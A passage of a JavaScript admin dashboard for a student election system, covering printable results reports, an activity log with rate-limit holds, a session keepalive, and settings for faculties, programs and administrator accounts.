            const rows = position.winners.map(winner => `<tr><td>${escapeHtml(position.title)}</td><td>${escapeHtml(winner.name)}</td></tr>`).join('');
            const tieRow = position.tie ? `<tr><td>${escapeHtml(position.title)}</td><td class="tie-cell"><strong>Tie — seat unfilled</strong>${position.tiedCandidates.length ? `<br>Cutoff: ${position.tiedCandidates.map(candidate => escapeHtml(candidate.name)).join(', ')}` : ''}</td></tr>` : '';
            return rows || tieRow || `<tr><td>${escapeHtml(position.title)}</td><td class="who-none">${position.noVotes ? 'No votes cast for this position' : 'No candidates on this position'}</td></tr>`;
        }).join('');
        return `<section class="${general ? 'general-section' : 'winners-section'} report-paper">
            ${reportPaperHeader(section, type, schoolYearLabel)}
            ${general ? generalPositions : `<table class="report-winners-table"><thead><tr><th scope="col">Position</th><th scope="col">Candidate Name</th></tr></thead><tbody>${winnerRows}</tbody></table>`}
            ${section.positions.some(position => position.tie) ? '<p class="tie-note">A cutoff tie leaves the affected seat unfilled.</p>' : ''}
        </section>`;
    }).join('');
    // The print window is an about:blank document; a <base> keeps the relative
    // logo paths from reportPaperHeader() pointing at this page's assets.
    const baseHref = (document && document.baseURI) || '';
    // <title> is intentionally empty: browsers print document.title in the
    // top-center header of every printed page, and the official document
    // must not carry that label. (The date, URL and page-number labels in
    // the print preview come from the browser's "Headers and footers"
    // print setting, not from this document.)
    return `<!DOCTYPE html><html><head><meta charset="UTF-8">${baseHref ? `<base href="${escapeHtml(baseHref)}">` : ''}<title></title>
    <style>
        body{font-family:Aptos,Calibri,'Segoe UI',Arial,sans-serif;color:#000;margin:0;padding:10mm 25.4mm 25.4mm;font-size:12pt;line-height:1.39;-webkit-print-color-adjust:exact;print-color-adjust:exact;}
        .report-paper{margin:0;}
        .report-paper-seal,.report-paper-wordmark{display:block;margin:0 auto;border:0;}
        .report-paper-seal{width:78.09pt;height:78.09pt;margin-bottom:10.2pt;}
        .report-paper-wordmark{width:156.19pt;height:26.2pt;margin-bottom:1.2pt;}
        .report-paper-kicker,.report-paper-year{margin:0;text-align:center;font-size:14pt;}
        .report-paper-title{position:relative;margin:0 0 8pt;text-align:center;font-size:18pt;font-weight:700;}
        .report-paper-title::after{content:"";position:absolute;top:25.2pt;left:0;width:465.75pt;border-top:1.5pt solid #000;transform:rotate(0.27deg);transform-origin:left top;}
        .report-paper-org{margin:0;text-align:center;font-size:16pt;font-weight:700;}
        .report-paper-election{margin:0 0 24.68pt;text-align:center;font-size:12pt;font-weight:700;}
        table{width:100%;border-collapse:collapse;table-layout:fixed;margin:0;}
        td{border:0;padding:0 5.4pt;text-align:left;font-size:12pt;line-height:1.21;vertical-align:top;color:#404040;}
        .general-position{margin:0 0 26.21pt;break-inside:avoid;page-break-inside:avoid;}
        .general-position h4{margin:0 0 9.25pt;font-size:14pt;font-weight:700;text-transform:uppercase;}
        .general-position-table .candidate-rank{width:33%;}
        .general-position-table .candidate-name{width:34%;}
        .general-position-table .candidate-votes{width:33%;text-align:right;}
        .general-position-table .is-winner td{color:#ee0000;font-size:14pt;font-weight:700;}
        .general-position-table .is-winner .candidate-rank{font-weight:700;}
        .general-position-table .is-winner .candidate-name{text-transform:uppercase;}
        .general-position-table .is-winner .candidate-votes{font-weight:700;}
        .winners-section .report-paper-election{margin-bottom:26.18pt;}
        .report-winners-table td{font-size:14pt;font-weight:700;color:#000;}
        .report-winners-table td:first-child{width:50%;}
        .report-winners-table td:last-child{text-align:right;}
        .report-winners-table tbody td{text-transform:uppercase;}
        .report-winners-table tbody td.tie-cell,.report-winners-table tbody td.who-none{text-transform:none;}
        .report-winners-table thead{display:none;}
        .tie-note{margin:0 0 8pt;font-size:12pt;font-weight:700;color:#333;}
        .general-section + .general-section{break-before:page;page-break-before:always;}
        .winners-section + .winners-section{break-before:page;page-break-before:always;}
        @media print{body{padding:0;}@page{margin:10mm 25.4mm 25.4mm;}.report-paper-seal,.report-paper-wordmark,.report-paper-kicker,.report-paper-year,.report-paper-title,.report-paper-org,.report-paper-election,.general-position h4{break-after:avoid;page-break-after:avoid;}}
    </style></head>
    <body>${sectionsHtml}</body></html>`;
}

function openReportPrintPreview(autoPrint = false){
    if (!lastReportData) { showToast('Generate a report first.', 'warning'); return; }
    const docHtml = reportPrintableHTML();
    if (!docHtml) { showToast('Select at least one election to print.', 'warning'); return; }
    const win = window.open('', '_blank');
    if (!win) { showToast('Please allow pop-ups to see the print preview.', 'warning'); return; }
    win.document.write(docHtml);
    win.document.close();
    win.focus();
    if (autoPrint === true) setTimeout(() => { try { win.print(); } catch (error) {} }, 300);
}

// ------------------------------------------------------------------
// LOGS PANEL
// ------------------------------------------------------------------
function logDayLabel(createdAt){
    const d = parseServerTimestamp(createdAt);
    const today = new Date();
    const yesterday = new Date(); yesterday.setDate(today.getDate() - 1);
    const sameDay = (a,b) => a.getFullYear()===b.getFullYear() && a.getMonth()===b.getMonth() && a.getDate()===b.getDate();
    if (sameDay(d, today)) return 'Today';
    if (sameDay(d, yesterday)) return 'Yesterday';
    return `${d.toLocaleDateString('en-US', {weekday:'long'})}, ${formatDisplayDate(d)}`;
}
function logTimeOnly(createdAt){
    const d = parseServerTimestamp(createdAt);
    return d.toLocaleTimeString('en-US', {hour:'numeric', minute:'2-digit'});
}
async function renderLogs(){
    // Mimics the actual shape (day header + a few log rows, repeated)
    // instead of a plain "Loading…" line, matching every other panel.
    document.getElementById('panel-logs').innerHTML = `
        <div class="logs-full" style="padding:1.25rem 1.5rem;">
            ${'<div class="skeleton skel-line w40" style="height:11px;margin:0 0 1rem;"></div>' + '<div class="skeleton skel-line" style="height:17px;"></div>'.repeat(3)}
            <div style="height:1.75rem;"></div>
            ${'<div class="skeleton skel-line w40" style="height:11px;margin:0 0 1rem;"></div>' + '<div class="skeleton skel-line" style="height:17px;"></div>'.repeat(2)}
        </div>
    `;
    try {
        const res = await fetch(`${LOGS_API}?limit=200`);
        const logs = await res.json();

        const logGroups = new Map();
        logs.forEach(l => {
            const dayLabel = logDayLabel(l.created_at);
            if (!logGroups.has(dayLabel)) logGroups.set(dayLabel, []);
            logGroups.get(dayLabel).push(l);
        });
        const html = [...logGroups.entries()].map(([dayLabel, entries]) => `
            <section class="log-day-group">
                <header class="log-day-header"><h3>${escapeHtml(dayLabel)}</h3><span>${entries.length} ${entries.length === 1 ? 'event' : 'events'}</span></header>
                <ol class="audit-trail">
                    ${entries.map(l => `<li class="log-item"><span class="log-dot"></span><time class="log-time" datetime="${escapeHtml(l.created_at)}">${escapeHtml(logTimeOnly(l.created_at))}</time><span class="log-text">${l.admin_username ? `<strong>${escapeHtml(l.admin_username)}</strong><span>Administrator</span>` : '<strong>System</strong><span>Automated event</span>'}${escapeHtml(formatActivityDates(l.action))}</span></li>`).join('')}
                </ol>
            </section>
        `).join('');

                // Batch A3: fetch the currently-hot throttle buckets for the card
        // above the log (non-critical - a failed fetch just skips the card,
        // the activity list still renders).
        let throttleHtml = '';
        try {
            const th = await fetch(`${LOGS_API}?throttled=1`).then(r => r.json());
            if (Array.isArray(th) && th.length) throttleHtml = renderThrottleCard(th);
        } catch (e) { /* card omitted */ }

        document.getElementById('panel-logs').innerHTML = `
            <div class="register-heading compact"><div><h2>Activity trail</h2><p>A chronological record of election changes, account administration, and maintenance actions.</p></div><div class="activity-heading"><span class="live-dot"></span>Latest 200 events</div></div>
            ${throttleHtml}
            <div class="logs-full">${html || '<div class="empty-state"><span class="empty-code">00</span><h3>No activity recorded</h3><p>Administrative actions will appear here as they happen.</p></div>'}</div>
        `;
    } catch (e) {
        document.getElementById('panel-logs').innerHTML = '<div class="alert alert-error">Could not load activity logs.</div>';
    }
}

// Batch A3: the "Login throttle" card - buckets that hit the 8-per-5-min
// rate limit inside the current window, with one-click unblock.
const THROTTLE_LABELS = { student_login: 'Student login', admin_login: 'Admin login', vote_submit: 'Vote submission' };
function throttleLabel(identifier){
    const prefix = Object.keys(THROTTLE_LABELS).find(p => identifier.startsWith(p + ':'));
    return prefix ? THROTTLE_LABELS[prefix] : 'Other';
}
function renderThrottleCard(rows){
    const itemHtml = rows.map(r => `
        <div class="throttle-row">
            <div class="throttle-info">
                <strong>${escapeHtml(throttleLabel(r.identifier))}</strong>
                <span class="throttle-id">${escapeHtml(r.identifier)}</span>
            </div>
            <span class="throttle-count">${escapeHtml(String(r.attempts))} attempt(s)</span>
            <button class="btn btn-secondary btn-sm" onclick="unblockThrottle('${escapeHtml(r.identifier)}')">Release hold</button>
        </div>`).join('');
    return `<section class="throttle-card">
        <div class="throttle-head"><div><span class="eyebrow">Access protection</span><h3>Rate-limit holds</h3></div><p>These identifiers reached a request limit in the last five minutes. Release a hold only when you recognize the activity.</p></div>
        ${itemHtml}
    </section>`;
}
async function unblockThrottle(identifier){
    try {
        const res = await fetch(LOGS_API, {
            method: 'DELETE',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ csrf_token: CSRF_TOKEN, identifier })
        });
        const data = await res.json();
        if (data.success) {
            showToast(`Unblocked ${identifier} - ${data.removed} attempt row(s) cleared.`, 'success');
            renderLogs();
        } else {
            showToast(data.error || 'Could not unblock that bucket.', 'error');
        }
    } catch (e) {
        showToast('Could not unblock that bucket.', 'error');
    }
}

// ------------------------------------------------------------------
// SESSION KEEPALIVE / IDLE WARNING
// Best-effort only — there's no server endpoint that reports the actual
// PHP session TTL, so this can't guarantee anything. What it does:
//   1) While the election wizard has unsaved changes, silently pings a
//      session-protected GET every 5 minutes so a long edit session
//      doesn't get logged out from under the admin mid-draft (typing
//      alone doesn't touch the server, so an idle tab is genuinely at
//      risk of PHP's session GC even while "in use").
//   2) If the admin is idle (no clicks/keystrokes/scrolling) for a
//      while, shows a dismissible banner suggesting they click to stay
//      signed in, instead of silently losing the session and finding
//      out only when the next action fails.
// ------------------------------------------------------------------
let lastActivityAt = Date.now();
['click', 'keydown', 'scroll', 'touchstart'].forEach(evt => {
    window.addEventListener(evt, () => { lastActivityAt = Date.now(); }, { passive: true });
});

let idleBannerEl = null;
function keepSessionAlive(){
    // A harmless, already-authenticated GET — just enough to touch the
    // session on the server so it doesn't expire mid-edit.
    fetch(ELECTIONS_API, { method: 'GET' }).catch(() => {});
    lastActivityAt = Date.now();
}

function dismissIdleBanner(){
    if (!idleBannerEl) return;
    idleBannerEl.remove();
    idleBannerEl = null;
}

function showIdleBanner(){
    if (idleBannerEl) return;
    idleBannerEl = document.createElement('div');
    idleBannerEl.className = 'idle-banner';
    idleBannerEl.innerHTML = `
        <span>You've been idle a while — your session may expire soon.</span>
        <button type="button" class="btn btn-primary btn-sm">Stay signed in</button>
    `;
    idleBannerEl.querySelector('button').addEventListener('click', () => {
        keepSessionAlive();
        dismissIdleBanner();
        showToast('Session refreshed.', 'success', { duration: 2500 });
    });
    document.body.appendChild(idleBannerEl);
}

const IDLE_WARNING_MS = 20 * 60 * 1000;    // warn after 20 min of no interaction
const WIZARD_KEEPALIVE_MS = 5 * 60 * 1000; // silent ping every 5 min while a draft is unsaved
let lastKeepaliveAt = Date.now();

setInterval(() => {
    if (wizardIsDirty() && Date.now() - lastKeepaliveAt > WIZARD_KEEPALIVE_MS) {
        lastKeepaliveAt = Date.now();
        keepSessionAlive();
        return; // actively editing counts as activity — no need to also nag with the idle banner
    }
    if (Date.now() - lastActivityAt > IDLE_WARNING_MS) {
        showIdleBanner();
    } else {
        dismissIdleBanner();
    }
}, 60 * 1000);

// SETTINGS PANEL — institutional reference data and maintenance.
// Faculty renames cascade to existing student and election records.
async function renderSettings(){
    document.getElementById('panel-settings').innerHTML = `
        <div class="skeleton skel-card" style="height:260px;"></div>
        <div class="skeleton skel-card" style="height:260px;"></div>
        <div class="skeleton skel-card" style="height:200px;"></div>
    `;
    await loadSettingsData(true);
    renderSettingsContent();
}

function renderSettingsContent(){
    const facultyOptionsHtml = (selectedId = null) => settingsData.departments.map(d => {
        const value = escapeHtml(String(d.id));
        const label = escapeHtml(d.name || d.code);
        const selected = selectedId !== null && String(d.id) === String(selectedId) ? ' selected' : '';
        return `<option value="${value}"${selected}>${label}</option>`;
    }).join('');
    const facultyOptions = facultyOptionsHtml();

    const deptRows = settingsData.departments.map((d, i) => {
        const editing = departmentEditKey === d.code;
        return `
        <div class="settings-row faculty-record${editing ? ' is-editing' : ''}">
            <div class="election-logo-badge">${electionLogoHtml('DSG', d.code)}</div>
            <input type="file" id="dept_logo_input_${i}" accept="image/*" style="display:none;" data-department-code="${escapeHtml(d.code)}" onchange="handleDeptLogoUpload(event, this.dataset.departmentCode)">
            <div class="faculty-record-main">
                <input type="text" class="name-field" id="dept_name_${i}" value="${escapeHtml(d.name)}" maxlength="150" placeholder="Faculty name" aria-label="Faculty name" ${editing ? '' : 'readonly'} onblur="saveDepartmentRow(${i})" onkeydown="handleDepartmentNameKey(event, ${i})">
            </div>
            <div class="faculty-record-actions">
                <button class="btn btn-secondary btn-sm" onclick="document.getElementById('dept_logo_input_${i}').click()" title="Upload a logo for this faculty">Set logo</button>
                ${d.logo ? `<button class="btn btn-ghost btn-sm" data-department-code="${escapeHtml(d.code)}" onclick="clearDeptLogo(this.dataset.departmentCode)" title="Remove this faculty's logo">Remove logo</button>` : ''}
                <button class="btn btn-secondary btn-sm" data-department-edit="${i}" ${editing ? 'disabled' : ''} onclick="startDepartmentEdit(${i})">Edit</button>
                <button class="btn btn-danger btn-sm" onclick="deleteDepartmentRow(${i})">Delete</button>
            </div>
        </div>`;
    }).join('');

    const programRows = (settingsData.programs || []).map(p => {
        const editing = programEditId === String(p.id);
        if (editing) {
            return `
            <div class="settings-row program-record is-editing">
                <div class="program-edit-fields">
                    <label><span>Program name</span><input type="text" id="program_name_${p.id}" value="${escapeHtml(p.name)}" maxlength="150"></label>
                    <label><span>Faculty</span><select id="program_faculty_${p.id}">${facultyOptionsHtml(p.department_id)}</select></label>
                </div>
                <div class="program-record-actions">
                    <button class="btn btn-primary btn-sm" ${programSavingId === String(p.id) ? 'disabled' : ''} onclick="saveProgramRow(${p.id})">Save</button>
                    <button class="btn btn-ghost btn-sm" onclick="cancelProgramEdit()">Cancel</button>
                </div>
            </div>`;
        }
        return `
        <div class="settings-row program-record">
            <div class="program-record-main"><strong>${escapeHtml(p.name)}</strong><span>${escapeHtml(p.faculty_name || 'Faculty not assigned')}</span></div>
            <div class="program-record-actions">
                <button class="btn btn-secondary btn-sm" onclick="editProgram(${p.id})">Edit</button>
                <button class="btn btn-danger btn-sm" data-program-id="${escapeHtml(String(p.id))}" onclick="deleteProgram(this.dataset.programId)">Delete</button>
            </div>
        </div>`;
    }).join('');

    const activeSy = schoolYearOptions.find(sy => sy.is_active) || schoolYearOptions[0];
    const schoolYearLabelHtml = activeSy
        ? `<div class="settings-row"><span class="status-pill active" title="Set automatically from today's calendar year">Current</span><span class="name-field" style="flex:1;">${escapeHtml(activeSy.label)}</span><span class="muted small">Current school year &mdash; set automatically from today's date.</span></div>`
        : `<div class="settings-row"><span class="muted small">No school year set yet.</span></div>`;

    document.getElementById('panel-settings').innerHTML = `
        <div class="register-heading">
            <div><h2>Settings</h2><p>Maintain institutional identity, enrollment rules, data retention, and access to this workspace.</p></div>
            <div class="activity-heading"><span class="live-dot"></span>Changes are audit logged</div>
        </div>
        <div class="settings-grid">
            <section class="settings-card organization-card">
                <div class="settings-section-heading"><div><h3>SSG</h3><p>Supreme Student Government identity.</p></div></div>
                <div class="logo-upload-row">
                    <div class="election-logo-badge">${electionLogoHtml('SSG', null)}</div>
                    <input type="file" id="ssgLogoInput" accept="image/*" style="display:none;" onchange="handleSsgLogoUpload(event)">
                    <div class="organization-logo-main"><strong>Supreme Student Government</strong></div>
                    <div class="settings-inline-actions organization-logo-actions"><button class="btn btn-secondary btn-sm" onclick="document.getElementById('ssgLogoInput').click()">Set logo</button>${ssgLogo ? `<button class="btn btn-ghost btn-sm" onclick="clearSsgLogo()">Remove</button>` : ''}</div>
                </div>
            </section>

            <section class="settings-card faculty-card">
                <div class="settings-section-heading"><h3>Faculty directory</h3><p>Used for department elections and student enrollment. Choose Edit, then click outside or press Enter to save.</p><div class="settings-heading-actions"><button class="btn btn-primary btn-sm" onclick="openAddDepartment()"><span class="settings-action-icon" aria-hidden="true"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"><path d="M12 5v14M5 12h14"/></svg></span>Add faculty</button></div></div>
                ${deptRows || '<p class="settings-empty">No faculties configured yet.</p>'}
                ${departmentAddOpen ? `<div class="settings-add-row settings-add-form">
                    <input type="text" id="newDeptName" placeholder="Full faculty name" maxlength="150" aria-label="New faculty name">
                    <button class="btn btn-primary btn-sm" onclick="createDepartment()">Add faculty</button>
                    <button class="btn btn-ghost btn-sm" onclick="closeAddDepartment()">Cancel</button>
                </div>` : ''}
            </section>

            <section class="settings-card programs-card">
                <div class="settings-section-heading"><h3>Programs</h3><p>Student majors grouped under their faculty. Programs do not change election eligibility.</p><div class="settings-heading-actions"><button class="btn btn-primary btn-sm" onclick="openAddProgram()"><span class="settings-action-icon" aria-hidden="true"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"><path d="M12 5v14M5 12h14"/></svg></span>Add program</button></div></div>
                ${programRows || '<p class="settings-empty">No programs configured yet.</p>'}
                ${programAddOpen ? `<div class="settings-add-form program-record is-editing">
                    <div class="program-edit-fields">
                        <label><span>Faculty</span><select id="newProgramFaculty" aria-label="Program faculty">${facultyOptions}</select></label>
                        <label><span>Program name</span><input type="text" id="newProgramName" placeholder="e.g. BS Information Technology" maxlength="150" aria-label="New program name"></label>
                    </div>
                    <div class="program-record-actions">
                        <button class="btn btn-primary btn-sm" onclick="createProgram()">Add program</button>
                        <button class="btn btn-ghost btn-sm" onclick="closeAddProgram()">Cancel</button>
                    </div>
                </div>` : ''}
            </section>

            <section class="settings-card calendar-card">
                <div class="settings-section-heading"><div><h3>Academic calendar</h3><p>School-year timing for enrollment and election records.</p></div></div>
                <div class="settings-subsection"><h4>Current school year</h4><p>Derived from today's calendar year. During 2026, the current school year is 2026-2027.</p>${schoolYearLabelHtml}</div>
            </section>

            <section class="settings-card admin-card">
                <div class="settings-section-heading"><div><h3>Administrator accounts</h3><p>Who can sign in, reset credentials, and manage elections.</p></div></div>
                <div id="adminAcctList"><p class="settings-empty">Loading accounts...</p></div>
                <div class="adminacct-add">
                    <h4>Add an administrator</h4>
                    <div class="settings-add-row">
                        <input type="text" id="newAdminUser" placeholder="Username" maxlength="50" aria-label="New administrator username">
                        <input type="email" id="newAdminEmail" placeholder="Email (optional)" maxlength="100" aria-label="New administrator email">
                        <input type="password" id="newAdminPass" placeholder="Initial password" maxlength="128" aria-label="New administrator password">
                        <button class="btn btn-primary btn-sm" onclick="createAdmin()">Add administrator</button>
                    </div>
                </div>
            </section>
        </div>
    `;
    loadAdminAccounts();
}

// ---------- Admin accounts (Batch B1) ----------
async function loadAdminAccounts(){
    try {
        const res = await fetch('api/admins.php');
        const list = await res.json();
        const host = document.getElementById('adminAcctList');
        if (!host || !Array.isArray(list)) return;
        host.innerHTML = list.map(a => `
            <div class="adminacct-row">
                <div class="adminacct-info">
                    <strong>${escapeHtml(a.username)}${a.is_me ? '<span class="you-badge">You</span>' : ''}</strong>
                    <span class="adminacct-meta">${escapeHtml(a.email || 'no email')} &middot; added ${escapeHtml(a.created_at ? formatDisplayDate(parseServerTimestamp(a.created_at)) : '—')}${a.last_login ? ' &middot; last login ' + escapeHtml(fmtDateTime(parseServerTimestamp(a.last_login))) : ' &middot; never logged in'}</span>
                </div>
                <button class="btn btn-secondary btn-sm" data-id="${a.id}" data-user="${escapeHtml(a.username)}" data-me="${a.is_me ? 1 : 0}" onclick="changeAdminPassword(this.dataset.id, this.dataset.user, this.dataset.me === '1')">Password</button>
                ${a.is_me ? '' : `<button class="btn btn-danger btn-sm" data-id="${a.id}" data-user="${escapeHtml(a.username)}" onclick="deleteAdmin(this.dataset.id, this.dataset.user)" title="Remove this admin">Delete</button>`}
            </div>`).join('') || '<p class="settings-empty">No accounts.</p>';
    } catch (e) { /* card keeps its loading line */ }
}
async function createAdmin(){
    const username = document.getElementById('newAdminUser').value.trim();
    const email = document.getElementById('newAdminEmail').value.trim();
    const password = document.getElementById('newAdminPass').value;
    if (!username) { showToast('Enter a username.', 'error'); return; }
    if (!password) { showToast('Enter an initial password.', 'error'); return; }
    try {
        const res = await fetch('api/admins.php', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ csrf_token: CSRF_TOKEN, username, email, password })
        });
        const data = await res.json();
        if (data.success) {
            showToast(`Admin account "${username}" created.`, 'success');
            document.getElementById('newAdminUser').value = '';
            document.getElementById('newAdminEmail').value = '';
            document.getElementById('newAdminPass').value = '';
            loadAdminAccounts();
        } else {
            showToast(data.error || 'Could not create the account.', 'error');
        }
    } catch (e) {
        showToast('Could not create the account.', 'error');
    }
}
async function changeAdminPassword(id, username, isMe){
    const next = prompt(`New password for "${username}" (8+ chars, letters and numbers):`, '');
    if (next === null || next === '') return;
    const payload = { csrf_token: CSRF_TOKEN, id: Number(id), password: next };
    if (isMe) {
        const cur = prompt('This is your own account - enter your CURRENT password to confirm:', '');
        if (cur === null) return;
        payload.current_password = cur;
    }
    try {
        const res = await fetch('api/admins.php', {
            method: 'PUT',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        });
        const data = await res.json();
        if (data.success) {
            showToast(`Password updated for "${username}".`, 'success');
            loadAdminAccounts();
        } else {
            showToast(data.error || 'Could not update the password.', 'error');
        }
    } catch (e) {
        showToast('Could not update the password.', 'error');
    }
}
async function deleteAdmin(id, username){
    if (!confirm(`Remove the admin account "${username}"? They will no longer be able to sign in.`)) return;
    try {
        const res = await fetch('api/admins.php', {
            method: 'DELETE',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ csrf_token: CSRF_TOKEN, id: Number(id) })
        });
        const data = await res.json();
        if (data.success) {
            showToast(`Admin account "${username}" removed.`, 'success');
            loadAdminAccounts();
        } else {
            showToast(data.error || 'Could not remove the account.', 'error');
        }
    } catch (e) {
        showToast('Could not remove the account.', 'error');
    }
}
// ---------- Faculties and programs ----------
function openAddDepartment(){
    if (!departmentAddOpen) {
        departmentAddOpen = true;
        renderSettingsContent();
    }
    document.getElementById('newDeptName')?.focus();
}

function closeAddDepartment(){
    departmentAddOpen = false;
    renderSettingsContent();
}

async function createDepartment(){
    const name = document.getElementById('newDeptName').value.trim();
    if (!name) { showToast('Enter a faculty name.', 'warning'); return; }
    try {
        const res = await fetch(SETTINGS_API, {
            method: 'POST',
            headers: {'Content-Type':'application/json'},
            body: JSON.stringify({csrf_token: CSRF_TOKEN, type:'department', name})
        });
        const data = await res.json();
        if (res.ok && data.success) {
            departmentAddOpen = false;
            addLog(`Added faculty "${name}"`);
            showToast('Faculty added.', 'success');
            await loadSettingsData(true);
            renderSettingsContent();
        } else {
            showToast(data.error || 'Could not add faculty.', 'error');
        }
    } catch (e) { showToast('Network error. Please try again.', 'error'); }
}

function startDepartmentEdit(i){
    const d = settingsData.departments[i];
    const input = document.getElementById(`dept_name_${i}`);
    if (!d || !input) return;
    departmentEditKey = d.code;
    input.readOnly = false;
    input.closest('.faculty-record')?.classList.add('is-editing');
    document.querySelector(`[data-department-edit="${i}"]`).disabled = true;
    input.focus();
    input.select();
}

function handleDepartmentNameKey(event, i){
    if (event.key === 'Enter') {
        event.preventDefault();
        saveDepartmentRow(i);
        return;
    }
    if (event.key !== 'Escape' || departmentSaving.has(settingsData.departments[i]?.code)) return;
    event.preventDefault();
    const d = settingsData.departments[i];
    const input = document.getElementById(`dept_name_${i}`);
    if (!d || !input) return;
    input.value = d.name;
    input.readOnly = true;
    departmentEditKey = null;
    input.closest('.faculty-record')?.classList.remove('is-editing');
    document.querySelector(`[data-department-edit="${i}"]`).disabled = false;
    input.blur();
}

async function saveDepartmentRow(i){
    const d = settingsData.departments[i];
    const input = document.getElementById(`dept_name_${i}`);
    if (!d || !input || input.readOnly || departmentSaving.has(d.code)) return;
    const newName = input.value.trim();
    if (!newName) { showToast('Faculty name cannot be empty.', 'error'); input.focus(); return; }

    departmentSaving.add(d.code);
    const nameChanged = newName !== d.name;
    try {
        if (nameChanged) {
            const confirmed = await showConfirmModal({
                title: 'Rename this faculty?',
                message: `Renaming "${d.name}" to "${newName}" will update every existing student and election currently using "${d.name}" so they use "${newName}" instead. This cannot be undone.`,
                confirmLabel: 'Rename & Update Records',
            });
            if (!confirmed) {
                input.value = d.name;
                input.readOnly = true;
                departmentEditKey = null;
                input.closest('.faculty-record')?.classList.remove('is-editing');
                document.querySelector(`[data-department-edit="${i}"]`).disabled = false;
                return;
            }
        }

        const res = await fetch(SETTINGS_API, {
            method: 'PUT',
            headers: {'Content-Type':'application/json'},
            body: JSON.stringify({csrf_token: CSRF_TOKEN, type:'department', old_code: d.code, name: newName})
        });
        const data = await res.json();
        if (res.ok && data.success) {
            let msg = 'Faculty saved.';
            if (nameChanged) {
                const parts = [];
                if (data.updated_students) parts.push(`${data.updated_students} student${data.updated_students===1?'':'s'}`);
                if (data.updated_elections) parts.push(`${data.updated_elections} election${data.updated_elections===1?'':'s'}`);
                msg = parts.length ? `Renamed — updated ${parts.join(' and ')}.` : 'Renamed.';
                allStudentsCache = null;
            }
            departmentEditKey = null;
            input.readOnly = true;
            addLog(`Updated faculty "${d.name}"${nameChanged ? ` → renamed to "${newName}"` : ''}`);
            showToast(msg, 'success');
            await loadSettingsData(true);
            renderSettingsContent();
        } else {
            showToast(data.error || 'Could not save.', 'error');
        }
    } catch (e) { showToast('Network error. Please try again.', 'error'); }
    finally { departmentSaving.delete(d.code); }
}

async function deleteDepartmentRow(i){
    const d = settingsData.departments[i];
    const confirmed = await showConfirmModal({
        title: 'Delete this faculty?',
        message: `"${escapeHtml(d.code)}" will be permanently removed. This is blocked while any student, election, candidate, or program still uses it.`,
        confirmLabel: 'Delete Faculty',
    });
    if (!confirmed) return;
    try {
        const res = await fetch(SETTINGS_API, {
            method: 'DELETE',
            headers: {'Content-Type':'application/json'},
            body: JSON.stringify({csrf_token: CSRF_TOKEN, type:'department', code: d.code})
        });
        const data = await res.json();
        if (res.ok && data.success) {
            addLog(`Deleted faculty "${escapeHtml(d.code)}"`);
            showToast('Faculty deleted.', 'success');
            await loadSettingsData(true);
            renderSettingsContent();
        } else {
            showToast(data.error || 'Delete failed.', 'error');
        }
    } catch (e) { showToast('Network error. Please try again.', 'error'); }
}

function openAddProgram(){
    if (!settingsData.departments.length) {
        showToast('Add a faculty before creating a program.', 'warning');
        return;
    }
    if (!programAddOpen) {
        programAddOpen = true;
        renderSettingsContent();
    }
    document.getElementById('newProgramName')?.focus();
}

function closeAddProgram(){
    programAddOpen = false;
    renderSettingsContent();
}

async function createProgram(){
    const facultyId = document.getElementById('newProgramFaculty')?.value;
    const name = document.getElementById('newProgramName')?.value.trim() || '';
    const numericFacultyId = Number(facultyId);
    if (!Number.isSafeInteger(numericFacultyId) || numericFacultyId <= 0) { showToast('Select a faculty.', 'warning'); return; }
    if (!name) { showToast('Enter a program name.', 'warning'); return; }
    try {
        const res = await fetch(SETTINGS_API, {
            method: 'POST',
            headers: {'Content-Type':'application/json'},
            body: JSON.stringify({csrf_token: CSRF_TOKEN, type:'program', department_id: numericFacultyId, name})
        });
        const data = await res.json();
        if (res.ok && data.success) {
            programAddOpen = false;
            addLog(`Added program "${name}"`);
            showToast('Program added.', 'success');
            await loadSettingsData(true);
            renderSettingsContent();
        } else {
            showToast(data.error || 'Could not add program.', 'error');
        }
    } catch (e) { showToast('Network error. Please try again.', 'error'); }
}

function editProgram(id){
    const program = (settingsData.programs || []).find(p => String(p.id) === String(id));
    if (!program) return;
    programEditId = String(program.id);
    renderSettingsContent();
    document.getElementById(`program_name_${program.id}`)?.focus();
}

function cancelProgramEdit(){
    if (programSavingId !== null) return;
    programEditId = null;
    renderSettingsContent();
}

async function saveProgramRow(id){
    const key = String(id);
    if (programSavingId === key) return;
    const program = (settingsData.programs || []).find(p => String(p.id) === key);
    if (!program) return;
    const name = document.getElementById(`program_name_${program.id}`)?.value.trim() || '';
    const departmentId = Number(document.getElementById(`program_faculty_${program.id}`)?.value);
    if (!name) { showToast('Program name cannot be empty.', 'error'); return; }
    if (!Number.isSafeInteger(departmentId) || departmentId <= 0) { showToast('Select a faculty.', 'warning'); return; }

    programSavingId = key;
    try {
        const res = await fetch(SETTINGS_API, {
            method: 'PUT',
            headers: {'Content-Type':'application/json'},
            body: JSON.stringify({csrf_token: CSRF_TOKEN, type:'program', id: Number(program.id), department_id: departmentId, name})
        });
        const data = await res.json();
        if (res.ok && data.success) {
            programEditId = null;
            addLog(`Updated program "${name}"`);
            showToast('Program saved.', 'success');
            await loadSettingsData(true);
            renderSettingsContent();
        } else {
            showToast(data.error || 'Could not save program.', 'error');
        }
    } catch (e) { showToast('Network error. Please try again.', 'error'); }
    finally { programSavingId = null; }
}

async function deleteProgram(id){
    const program = (settingsData.programs || []).find(p => String(p.id) === String(id));
    if (!program) return;
    const confirmed = await showConfirmModal({
        title: 'Delete this program?',
        message: `"${escapeHtml(program.name)}" will be removed from ${escapeHtml(program.faculty_name || 'this faculty')}.`,
        confirmLabel: 'Delete Program',
    });
    if (!confirmed) return;
    try {
        const res = await fetch(SETTINGS_API, {
            method: 'DELETE',
            headers: {'Content-Type':'application/json'},
            body: JSON.stringify({csrf_token: CSRF_TOKEN, type:'program', id: Number(program.id)})
        });
        const data = await res.json();
        if (res.ok && data.success) {
            if (programEditId === String(program.id)) programEditId = null;
            addLog(`Deleted program "${escapeHtml(program.name)}"`);
            showToast('Program deleted.', 'success');
            await loadSettingsData(true);
            renderSettingsContent();
        } else {
